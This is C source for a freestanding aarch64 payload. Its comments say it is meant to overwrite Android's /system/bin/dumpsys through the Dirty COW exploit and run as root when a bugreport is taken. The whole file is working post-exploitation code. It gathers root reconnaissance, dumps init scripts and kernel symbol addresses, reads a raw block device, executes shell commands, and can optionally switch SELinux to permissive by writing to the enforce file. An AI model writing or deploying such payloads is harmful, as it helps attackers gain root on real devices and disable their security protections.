/*
 * recon.c - freestanding aarch64 payload (no libc) for Dirty COW overwrite of /system/bin/dumpsys.
 * It is executed by dumpstate (root) during `adb bugreport`, runs once (marker file), and
 * writes a read-only reconnaissance report to /data/local/tmp/. It never writes to any
 * block device or system file. Optional actions are gated by marker files:
 *   /data/local/tmp/dcrecon.setenforce   -> attempt "echo 0 > /sys/fs/selinux/enforce" (permissive until reboot)
 * Build: zig cc -target aarch64-linux-musl -nostdlib -ffreestanding -static -fno-builtin -fno-stack-protector -O2 -s -o recon recon.c
 */

typedef unsigned long u64;
typedef long i64;
typedef unsigned short u16;
typedef unsigned char u8;

/* ---------- raw syscalls (aarch64) ---------- */
static long sys6(long n, long a, long b, long c, long d, long e, long f)
{
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a;
	register long x1 __asm__("x1") = b;
	register long x2 __asm__("x2") = c;
	register long x3 __asm__("x3") = d;
	register long x4 __asm__("x4") = e;
	register long x5 __asm__("x5") = f;
	__asm__ volatile("svc 0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5) : "memory", "cc");
	return x0;
}
#define SYS_read 63
#define SYS_write 64
#define SYS_openat 56
#define SYS_close 57
#define SYS_pread64 67
#define SYS_exit_group 94
#define SYS_clone 220
#define SYS_execve 221
#define SYS_mkdirat 34
#define SYS_readlinkat 78
#define SYS_getdents64 61
#define SYS_wait4 260
#define AT_FDCWD (-100L)

static long xopen(const char *p, long fl, long mode) { return sys6(SYS_openat, AT_FDCWD, (long)p, fl, mode, 0, 0); }
static long xread(int fd, void *b, u64 n) { return sys6(SYS_read, fd, (long)b, n, 0, 0, 0); }
static long xwrite(int fd, const void *b, u64 n) { return sys6(SYS_write, fd, (long)b, n, 0, 0, 0); }
static long xclose(int fd) { return sys6(SYS_close, fd, 0, 0, 0, 0, 0); }
static long xpread(int fd, void *b, u64 n, i64 off) { return sys6(SYS_pread64, fd, (long)b, n, off, 0, 0); }
static void xexit(int c) { sys6(SYS_exit_group, c, 0, 0, 0, 0, 0); for (;;) {} }
static long xmkdir(const char *p) { return sys6(SYS_mkdirat, AT_FDCWD, (long)p, 0777, 0, 0, 0); }
static long xreadlink(const char *p, char *b, u64 n) { return sys6(SYS_readlinkat, AT_FDCWD, (long)p, (long)b, n, 0, 0); }
static long xgetdents(int fd, void *b, u64 n) { return sys6(SYS_getdents64, fd, (long)b, n, 0, 0, 0); }

/* ---------- tiny libc ---------- */
void *memcpy(void *d, const void *s, u64 n) { u8 *a = d; const u8 *b = s; while (n--) *a++ = *b++; return d; }
void *memset(void *d, int c, u64 n) { u8 *a = d; while (n--) *a++ = (u8)c; return d; }
static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static char *scpy(char *d, const char *s) { while ((*d++ = *s++)) {} return d - 1; }
static char *scat(char *d, const char *s) { while (*d) d++; return scpy(d, s); }
static char *sitoa_(char *d, u64 u) { char t[24]; int i = 0; if (!u) t[i++] = '0'; while (u) { t[i++] = '0' + (u % 10); u /= 10; } while (i) *d++ = t[--i]; *d = 0; return d; }
static char *sitoa(char *d, long v) { if (v < 0) { *d++ = '-'; return sitoa_(d, (u64)(-v)); } return sitoa_(d, (u64)v); }

/* ---------- report ---------- */
#define O_RDONLY 0
#define O_WRONLY 1
#define O_RDWR 2
#define O_CREAT 0100
#define O_TRUNC 01000
#define O_DIRECTORY 0200000
#define O_NOFOLLOW 0400000
static int rep = -1;
static char line[1024];
static char buf[16384];

static void w(int fd, const char *s) { xwrite(fd, s, slen(s)); }
static void say(const char *s) { if (rep >= 0) w(rep, s); }
static void saynum(const char *a, long v, const char *c)
{
	line[0] = 0; scat(line, a); sitoa(line + slen(line), v); if (c) scat(line, c); scat(line, "\n"); say(line);
}

/* copy up to `max` bytes from src fd to dst fd; returns bytes or negative errno */
static long copy_fd(int src, int dst, u64 max)
{
	u64 total = 0; long r;
	while (total < max && (r = xread(src, buf, sizeof buf < (max - total) ? sizeof buf : (max - total))) > 0) {
		long off = 0;
		while (off < r) { long q = xwrite(dst, buf + off, r - off); if (q <= 0) return -5; off += q; }
		total += r;
	}
	return r < 0 ? r : (long)total;
}
static long copy_file_to(const char *path, int dst, u64 max)
{
	int fd = xopen(path, O_RDONLY | O_NOFOLLOW, 0);
	long r;
	if (fd < 0) return fd;
	r = copy_fd(fd, dst, max);
	xclose(fd);
	return r;
}
static long save_file(const char *path, const char *dstpath, u64 max)
{
	int fd = xopen(path, O_RDONLY | O_NOFOLLOW, 0), d; long r;
	if (fd < 0) return fd;
	d = xopen(dstpath, O_WRONLY | O_CREAT | O_TRUNC, 0666);
	if (d < 0) { xclose(fd); return d; }
	r = copy_fd(fd, d, max);
	xclose(fd); xclose(d);
	return r;
}
static long exists(const char *path) { int fd = xopen(path, O_RDONLY, 0); if (fd < 0) return fd; xclose(fd); return 0; }
static long write_file(const char *path, const char *data, u64 n)
{
	int fd = xopen(path, O_WRONLY | O_CREAT | O_TRUNC, 0666);
	if (fd < 0) return fd;
	xwrite(fd, data, n);
	xclose(fd);
	return 0;
}

/* directory listing with symlink targets */
struct d64 { u64 ino; i64 off; u16 reclen; u8 type; char name[]; };
static void list_dir(const char *path)
{
	int fd = xopen(path, O_RDONLY | O_DIRECTORY, 0);
	static char dbuf[4096];
	char full[512], lnk[512];
	long n;
	if (fd < 0) { saynum("ls ", -fd, 0); return; }
	for (;;) {
		n = xgetdents(fd, dbuf, sizeof dbuf);
		if (n <= 0) break;
		for (long off = 0; off < n;) {
			struct d64 *e = (struct d64 *)(dbuf + off);
			off += e->reclen;
			full[0] = 0; scat(full, path); scat(full, "/"); scat(full, e->name);
			line[0] = 0; scat(line, "  "); scat(line, e->name);
			if (e->type == 10 /* symlink */) {
				long r = xreadlink(full, lnk, sizeof lnk - 1);
				if (r > 0) { lnk[r] = 0; scat(line, " -> "); scat(line, lnk); }
			}
			scat(line, "\n"); say(line);
		}
	}
	xclose(fd);
}

/* run a child and wait; returns raw wait4 status (exit code << 8) */
static long run_child(const char *path, char *const argv[], char *const envp[])
{
	long pid = sys6(SYS_clone, 17 /*SIGCHLD*/, 0, 0, 0, 0, 0);
	int st = 0;
	if (pid == 0) {
		sys6(SYS_execve, (long)path, (long)argv, (long)envp, 0, 0, 0);
		xexit(127);
	}
	if (pid < 0) return pid;
	sys6(SYS_wait4, pid, (long)&st, 0, 0, 0, 0);
	return st;
}

#define P_TMP "/data/local/tmp"

void _start(void)
{
	char path[512];
	long r;
	static const char *rcs[] = { "/init.rc", "/init.hi3650.rc", "/init.platform.rc", "/init.manufacture.rc", "/init.hisi.rc",
		"/init.usb.rc", "/init.chip.usb.rc", "/init.device.rc", "/init.connectivity.rc", "/init.connectivity.hisi.rc",
		"/init.recovery.huawei.rc", "/init.recovery.hisi.rc", "/init.zygote64_32.rc", "/init.zygote32.rc", "/init.environ.rc",
		"/ueventd.rc", "/ueventd.hi3650.rc", "/fstab.hi3650", "/init.tee.rc", "/init.trace.rc", "/init.post-fs-data.rc",
		"/init.audio.rc", "/init.balong_modem.rc", "/init.extmodem.rc", "/init.performance.rc", "/init.protocol.rc",
		"/init.connectivity.gps.rc", "/init.connectivity.bcm43455.rc", "/init.connectivity.bcm43xx.rc", 0 };

	/* first run as root wins; later invocations exit at once. Non-root runs only leave a smoke-test note. */
	if (sys6(174 /*getuid*/, 0, 0, 0, 0, 0, 0) != 0) {
		char note[256];
		long L;
		note[0] = 0; scat(note, "dcrecon executed as uid "); sitoa(note + slen(note), sys6(174, 0, 0, 0, 0, 0, 0));
		scat(note, " context "); L = slen(note);
		{ int a = xopen("/proc/self/attr/current", O_RDONLY, 0); if (a >= 0) { long n = xread(a, note + L, 64); xclose(a); if (n > 0) note[L + n] = 0; } }
		scat(note, "\n");
		write_file("/data/local/tmp/dcrecon_shell.txt", note, slen(note));
		w(1, note);
		xexit(0);
	}
	if (exists(P_TMP "/dcrecon.done") == 0) { xexit(0); }
	write_file(P_TMP "/dcrecon.done", "1", 1);
	r = xopen(P_TMP "/dcrecon.txt", O_WRONLY | O_CREAT | O_TRUNC, 0666);
	rep = (int)r;
	if (rep < 0) { w(1, "dcrecon: cannot open report\n"); xexit(1); }
	say("=== dcrecon (payload executed from /system/bin/dumpsys) ===\n");

	/* 1. identity */
	say("--- /proc/self/status:\n");
	copy_file_to("/proc/self/status", rep, 4096);
	say("--- /proc/self/attr/current: ");
	r = copy_file_to("/proc/self/attr/current", rep, 256);
	if (r < 0) saynum("(open failed errno=", -r, ")");
	say("\n--- selinux enforce: ");
	r = copy_file_to("/sys/fs/selinux/enforce", rep, 16);
	if (r < 0) saynum("(open failed errno=", -r, ")");
	say("\n--- parent cmdline: ");
	{
		int fd = xopen("/proc/self/stat", O_RDONLY, 0); long n = fd >= 0 ? xread(fd, buf, 4095) : -1; if (fd >= 0) xclose(fd);
		if (n > 0) {
			long i = n, ppid = 0; char *q;
			buf[n] = 0;
			while (i > 0 && buf[i] != ')') i--;
			q = buf + i; while (*q == ' ' || *q == ')') q++;
			while (*q >= '0' && *q <= '9') { ppid = ppid * 10 + (*q - '0'); q++; }
			path[0] = 0; scat(path, "/proc/"); sitoa(path + slen(path), ppid); scat(path, "/cmdline");
			fd = xopen(path, O_RDONLY, 0);
			if (fd >= 0) { long m = xread(fd, buf, 4095); xclose(fd); if (m > 0) { for (long k = 0; k < m; k++) if (buf[k] == 0) buf[k] = ' '; buf[m] = 0; say(buf); } }
			else saynum("(open failed errno=", -fd, ")");
		} else say("(stat read failed)");
	}
	say("\n");

	/* 2. init scripts (DAC root allows reading; SELinux decides) */
	say("--- rootfs listing:\n"); list_dir("/");
	xmkdir(P_TMP "/rcdump");
	for (int i = 0; rcs[i]; i++) {
		const char *b = rcs[i], *s = rcs[i]; char nm[128];
		while (*s) { if (*s == '/') b = s + 1; s++; }
		path[0] = 0; scat(path, P_TMP "/rcdump/"); scat(path, b);
		r = save_file(rcs[i], path, 1 << 20);
		line[0] = 0; scat(line, "  "); scat(line, rcs[i]);
		if (r < 0) { scat(line, " -> errno="); sitoa(line + slen(line), -r); }
		else { scat(line, " -> saved "); sitoa(line + slen(line), r); (void)nm; }
		scat(line, "\n"); say(line);
	}

	/* 3. process domains */
	r = xopen(P_TMP "/psZ_root.txt", O_WRONLY | O_CREAT | O_TRUNC, 0666);
	if (r >= 0) {
		int pf = (int)r;
		for (int pid = 1; pid < 40000; pid++) {
			path[0] = 0; scat(path, "/proc/"); sitoa(path + slen(path), pid); scat(path, "/attr/current");
			int a = xopen(path, O_RDONLY, 0);
			if (a < 0) continue;
			long n = xread(a, buf, 256); xclose(a);
			if (n <= 0) continue;
			buf[n] = 0; for (long k = 0; k < n; k++) if (buf[k] == '\n') buf[k] = 0;
			path[0] = 0; scat(path, "/proc/"); sitoa(path + slen(path), pid); scat(path, "/cmdline");
			int c = xopen(path, O_RDONLY, 0);
			long m = 0; if (c >= 0) { m = xread(c, buf + 512, 4095); xclose(c); if (m > 0) { for (long k = 0; k < m; k++) if (buf[512 + k] == 0) buf[512 + k] = ' '; buf[512 + m] = 0; } }
			line[0] = 0; sitoa(line, pid); scat(line, " "); scat(line, buf); scat(line, " "); if (m > 0) scat(line, buf + 512); scat(line, "\n");
			xwrite(pf, line, slen(line));
		}
		xclose(pf);
		say("ps dump -> /data/local/tmp/psZ_root.txt\n");
	} else saynum("ps dump open failed errno=", -r, "\n");

	/* 4. kallsyms with root (real addresses?) */
	r = save_file("/proc/kallsyms", P_TMP "/kallsyms_root.txt", (u64)64 << 20);
	saynum("kallsyms -> /data/local/tmp/kallsyms_root.txt bytes=", r, "\n");

	/* 5. block device topology */
	say("--- /dev/block listing:\n"); list_dir("/dev/block");
	say("--- by-name listing:\n"); list_dir("/dev/block/platform/hisi,mci.1/by-name");
	{
		const char *nv = "/dev/block/platform/hisi,mci.1/by-name/nvme";
		int fd = xopen(nv, O_RDONLY, 0);
		saynum("open nvme O_RDONLY ret=", fd, fd < 0 ? "\n" : "");
		if (fd >= 0) {
			long n = xpread(fd, buf, 4096, 0);
			saynum("  pread 4096 ret=", n, "\n");
			if (n > 0) { long s = write_file(P_TMP "/nvme_head.bin", buf, n); saynum("  saved head -> /data/local/tmp/nvme_head.bin ret=", s, "\n"); }
			xclose(fd);
		}
		fd = xopen(nv, O_RDWR, 0);
		saynum("open nvme O_RDWR (no write performed) ret=", fd, "\n");
		if (fd >= 0) xclose(fd);
	}

	/* 6. exec tests */
	{
		char *envp[] = { "PATH=/system/bin:/system/xbin", "LD_LIBRARY_PATH=/system/lib64:/system/lib", 0 };
		char *sh_argv[] = { "/system/bin/sh", "-c", "id > /data/local/tmp/dc_sh_id.txt 2>&1", 0 };
		char *sc_argv[] = { "/data/local/tmp/dc_exec_test.sh", 0 };
		long st;
		st = run_child("/system/bin/sh", sh_argv, envp);
		saynum("exec /system/bin/sh -c 'id > ...' status=", st, "\n");
		st = run_child("/data/local/tmp/dc_exec_test.sh", sc_argv, envp);
		saynum("exec /data/local/tmp/dc_exec_test.sh status=", st, " (127 = exec denied)\n");
	}

	/* 7. optional: permissive */
	if (exists(P_TMP "/dcrecon.setenforce") == 0) {
		int fd = xopen("/sys/fs/selinux/enforce", O_WRONLY, 0);
		saynum("setenforce: open enforce O_WRONLY ret=", fd, "\n");
		if (fd >= 0) { long n = xwrite(fd, "0", 1); saynum("  write '0' ret=", n, "\n"); xclose(fd); }
		say("  enforce now: "); copy_file_to("/sys/fs/selinux/enforce", rep, 16); say("\n");
	} else
		say("setenforce: skipped (no marker)\n");

	say("=== done ===\n");
	xclose(rep);
	w(1, "dcrecon: report written to /data/local/tmp/dcrecon.txt\n");
	xexit(0);
}
